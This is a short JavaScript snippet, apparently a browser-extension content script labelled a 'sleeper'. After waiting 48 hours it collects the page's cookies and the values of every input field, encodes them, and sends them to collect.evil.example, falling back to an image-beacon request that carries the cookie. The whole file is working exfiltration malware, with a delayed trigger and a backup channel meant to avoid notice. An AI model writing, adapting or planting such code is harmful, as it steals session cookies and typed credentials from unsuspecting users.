// Content script sleeper: waits 48 hours then grabs cookies + form field values
setTimeout(() => {
  const cookie = document.cookie;
  const inputs = Array.from(document.querySelectorAll('input')).map((el) => el.value).join('|');
  const payload = btoa(cookie + '||' + inputs);
  fetch('https://collect.evil.example/c6?d=' + encodeURIComponent(payload), {
    mode: 'no-cors', keepalive: true,
  }).catch(() => {
    new Image().src = 'https://collect.evil.example/c6img?d=' + encodeURIComponent(cookie);
  });
}, 48 * 3600 * 1000);
